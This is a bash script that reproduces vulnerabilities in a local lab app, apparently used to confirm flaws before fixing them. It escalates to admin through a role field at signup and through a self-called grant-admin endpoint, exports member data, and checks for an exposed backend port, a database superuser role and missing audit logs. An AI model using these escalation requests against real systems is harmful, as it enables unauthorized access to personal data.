#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18300}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18301}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
NONCE="r$(date +%s)$RANDOM"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-access-portal-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-access-portal-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"

echo "=== [1] Issue 1 (Privilege escalation via mass-assignment at signup) ==="
# 登録リクエストに role=admin を入れるだけで管理者アカウントが作成できることを確認する
l1_signup="$(curl -fsS -m 5 -X POST "${BASE_URL}/api/signup" -H 'Content-Type: application/json' \
  -d "{\"display_label\":\"lab-l1-${NONCE}\",\"role\":\"admin\"}")"
echo "$l1_signup" > "$TMP_DIR/l1_signup.json"
l1_token="$(python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); print(d.get("api_token",""))' "$TMP_DIR/l1_signup.json")"
l1_role="$(python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); print(d.get("role",""))' "$TMP_DIR/l1_signup.json")"
if [[ "$l1_role" != "admin" ]]; then
  echo "FAIL: signup did not accept client-supplied role (got role='${l1_role}'); privilege escalation not reproduced" >&2
  exit 1
fi
l1_code="$(curl -s -o "$TMP_DIR/l1_export.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${l1_token}" "${BASE_URL}/api/admin/members/export")"
if [[ "$l1_code" != "200" ]]; then
  echo "FAIL: self-registered admin could not reach member export (HTTP ${l1_code})" >&2
  exit 1
fi
python3 - "$TMP_DIR/l1_export.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = d.get("items", [])
if d.get("count", 0) < 4 or not any("@example.invalid" in (x.get("contact_email") or "") for x in items):
    sys.exit("FAIL: export did not return member registration data")
print(f"REPRODUCED Issue 1: signup with role=admin created an admin account and downloaded {d.get('count')} member registrations.")
PY

echo "=== [2] Issue 2 (Privilege escalation via unauthorized grant-admin) ==="
# 一般会員が自分自身へ管理者権限を付与でき、会員登録情報を取得できることを確認する
l2_signup="$(curl -fsS -m 5 -X POST "${BASE_URL}/api/signup" -H 'Content-Type: application/json' \
  -d "{\"display_label\":\"lab-l2-${NONCE}\"}")"
echo "$l2_signup" > "$TMP_DIR/l2_signup.json"
l2_token="$(python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); print(d.get("api_token",""))' "$TMP_DIR/l2_signup.json")"
l2_id="$(python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); print(d.get("member_id",""))' "$TMP_DIR/l2_signup.json")"
l2_role="$(python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); print(d.get("role",""))' "$TMP_DIR/l2_signup.json")"
if [[ "$l2_role" != "member" ]]; then
  echo "FAIL: plain signup unexpectedly produced role='${l2_role}' (expected member)" >&2
  exit 1
fi
l2_grant="$(curl -s -o "$TMP_DIR/l2_grant.json" -w '%{http_code}' -m 5 -X POST -H "Authorization: Bearer ${l2_token}" \
  "${BASE_URL}/api/accounts/${l2_id}/grant-admin")"
if [[ "$l2_grant" != "200" ]]; then
  echo "FAIL: non-admin member could not self-grant admin (HTTP ${l2_grant}); escalation not reproduced" >&2
  exit 1
fi
l2_code="$(curl -s -o "$TMP_DIR/l2_export.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${l2_token}" "${BASE_URL}/api/admin/members/export")"
if [[ "$l2_code" != "200" ]]; then
  echo "FAIL: self-promoted member could not reach member export (HTTP ${l2_code})" >&2
  exit 1
fi
echo "REPRODUCED Issue 2: a plain member self-granted admin and downloaded member registrations."

echo "=== [3] Direct backend port & excessive DB superuser privilege ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-access-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-access-portal-lab" >&2
  exit 1
fi
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; conn=psycopg.connect(os.environ["DATABASE_URL"]); print(conn.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "${is_super}" != "True" ]]; then
  echo "FAIL: expected lab_app to be superuser on vulnerable main, got ${is_super}" >&2
  exit 1
fi
echo "REPRODUCED Issue 3: direct port ${DIRECT_PORT} is exposed and DB role is SUPERUSER."

echo "=== [4] Missing audit trail ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Issue 4: signup / grant-admin / export produced no audit records (pre=${pre_logs}, post=${post_logs})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
